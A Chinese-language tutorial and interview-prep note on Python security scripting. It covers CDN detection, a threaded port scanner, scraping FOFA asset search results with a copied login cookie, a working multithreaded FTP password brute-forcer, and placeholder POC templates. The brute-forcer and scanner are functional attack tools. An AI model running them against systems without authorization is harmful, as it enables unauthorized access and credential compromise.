# Python 安全开发实践

> 一句话概述：把 Python 基础用到安全实战——**CDN 检测、端口扫描、FOFA 批量资产提取、FTP 爆破**四个脚本吃透后，写 POC/EXP 就入门了。核心模式：**requests 发请求 + 解析提取 + 多线程提速 + 容错**。

## 一、核心速记（★重点）

- ★重点：安全脚本四件套——**requests（请求）、解析（正则/lxml）、多线程（threading+queue）、异常处理（try/except）**。
- ★重点：模拟登录态——爬取需要登录的数据时，**从浏览器复制 Cookie/User-Agent 放进 headers**，用 requests 冒充登录用户。
- ★重点：HTML 数据提取——**lxml XPath**（比正则直观）：`html.xpath("//div[@class='xx']//a/@href")`。
- ★重点：端口扫描用 **`socket.connect_ex()`**：返回 0 = 端口开放（比 connect 快、不抛异常）。
- ★重点：爆破脚本核心——**双层循环字典 + try/except 容错 + 成功打印**；提速用**多线程 + queue 队列**（取走即消失，避免重复尝试）。
- ★重点：写 POC 流程——**请求目标 → 检查特征响应 → 输出存在/不存在**；注意无害（不写入、不破坏）。

## 二、实战脚本一：CDN 检测

```python
import os, socket

def check_cdn(domain):
    result = os.popen("nslookup " + domain).read()
    # 简单粗暴：解析出的 IP 超过 10 个点（多 IP）≈ 有 CDN
    if result.count(".") > 10:
        print(domain, "有 CDN")
    else:
        print(domain, "无 CDN，真实IP:", socket.gethostbyname(domain))
```

## 三、实战脚本二：端口扫描

```python
import socket, threading

def scan(ip, port):
    s = socket.socket()
    s.settimeout(1)
    result = s.connect_ex((ip, port))   # 0 = 开放
    if result == 0:
        print(f"{ip}:{port} 开放")
    s.close()

ip = "192.168.2.104"
ports = [21, 22, 80, 443, 3389, 3306]
for p in ports:
    threading.Thread(target=scan, args=(ip, p)).start()
```

★重点：`connect_ex` 比 `connect` 好——不抛异常、返回数字、速度快。

## 四、实战脚本三：FOFA 批量资产提取

### 流程

1. 浏览器登录 FOFA 搜索，复制搜索条件（base64 编码）和 Cookie。
2. 用 requests 带 Cookie 发请求，拿 HTML 源码。
3. lxml XPath 提取 IP 地址列表。
4. 翻页：URL 加页码参数，for 循环批量抓取。

```python
import requests, base64
from lxml import etree

headers = {
    "Cookie": "你的登录Cookie",
    "User-Agent": "Mozilla/5.0 ..."
}
search = base64.b64encode("ip=\"1.1.1.0/24\"".encode()).decode()
url = f"https://fofa.info/result?qbase64={search}"

resp = requests.get(url, headers=headers)
html = etree.HTML(resp.text)
ips = html.xpath("//a[contains(@href,'ip=')]/@href")
for ip in ips:
    print(ip)
```

要点：**Cookie 是身份凭证**，不带上会返回登录页；提取语法不熟就 F12 看元素结构再写 XPath。

## 五、实战脚本四：FTP 爆破（多线程 + 队列）

```python
import ftplib, threading, queue, time

def ftp_brute(ip):
    while not q.empty():
        info = q.get()
        user, pwd = info.split("|")
        try:
            ftp = ftplib.FTP()
            ftp.connect(ip, 21)
            ftp.login(user, pwd)          # 不报错 = 登录成功
            print("[+] 爆破成功:", user, pwd)
            ftp.quit()
        except Exception:
            print("[-] 失败:", user, pwd)
            time.sleep(0.5)

q = queue.Queue()
for user in open("users.txt"):
    user = user.replace("\n", "")
    for pwd in open("pass.txt"):
        pwd = pwd.replace("\n", "")
        q.put(user + "|" + pwd)           # 所有组合入队

for i in range(10):                       # 10 个线程并发
    threading.Thread(target=ftp_brute, args=("192.168.2.63",)).start()
```

★重点：**queue 的 get() 取走即删**——多个线程并发取任务不会重复；`try/except` 保证失败不中断；可以 `time.sleep` 限速防封。

## 六、写 POC 通用模板

```python
import requests

def poc(url):
    payload_url = url + "/漏洞路径"
    r = requests.get(payload_url, timeout=5)
    if "漏洞特征字符串" in r.text:
        print(f"[+] {url} 存在漏洞")
    else:
        print(f"[-] {url} 无漏洞")

for target in open("targets.txt"):
    poc(target.strip())
```

## 七、面试问答（高频）

**Q1：用 Python 做过什么安全工具？**
答：做过 CDN 检测脚本（nslookup 解析判断多 IP）、端口扫描（socket.connect_ex）、FOFA 批量提取资产（requests+lxml）、FTP 爆破（ftplib+多线程队列）。

**Q2：端口扫描为什么用 connect_ex？**
答：connect_ex 不抛异常，返回 0 表示端口开放，速度和容错都比 connect 好。

**Q3：爬取需要登录的页面怎么做？**
答：从浏览器复制登录后的 Cookie 和 User-Agent，放进 requests 的 headers 里，即可冒充登录状态请求。

**Q4：爆破脚本怎么提速？**
答：把用户名密码组合放入 queue 队列，开多个 threading 线程并发取任务；queue 取走即删避免重复。

**Q5：POC 怎么写？**
答：requests 发请求到漏洞路径，检查响应中是否有漏洞特征（报错信息、特殊响应头、版本标识），输出存在/不存在；注意 POC 要无害。

## 八、记忆要点

- 一句话：**requests 打天下，lxml 提数据，threading+queue 加速爆破，try/except 保平安**。
- 脚本公式：**请求（带 Cookie）→ 解析（XPath/正则）→ 判断（特征/返回码）→ 输出**。

## 八、脚本调试与优化技巧

### 1. 调试

- 打印中间结果：`print(resp.status_code)`、`print(html[:500])` 看原始数据。
- 解析失败先确认"拿到的是登录页还是目标页"。
- 请求失败加超时：`requests.get(url, timeout=5)`。

### 2. 优化

- 多线程提速（注意目标负载与合规）。
- 字典太大先测试小样本，确认逻辑再跑全量。
- 爆破加 `time.sleep` 限速，避免封 IP。
- 结果保存到文件：`open('result.txt','a').write(...)`。

### 3. 打包成 EXE

```bash
pip install pyinstaller
pyinstaller -F 脚本.py       # 生成单文件 exe
```

## 九、POC 实战模板（完整版）

```python
import requests, sys

def check(url):
    headers = {"User-Agent": "Mozilla/5.0"}
    try:
        r = requests.get(url + "/目标路径", headers=headers, timeout=5)
        if "漏洞特征" in r.text:
            print(f"[+] {url} 存在漏洞")
            return True
        else:
            print(f"[-] {url} 未发现漏洞")
    except Exception as e:
        print(f"[!] {url} 请求失败: {e}")
    return False

if __name__ == "__main__":
    for line in open("targets.txt"):
        check(line.strip())
```

★重点：写 POC 的三要素——**请求目标、识别特征、输出结论**；写 EXP 前必须用 POC 确认漏洞真实存在。
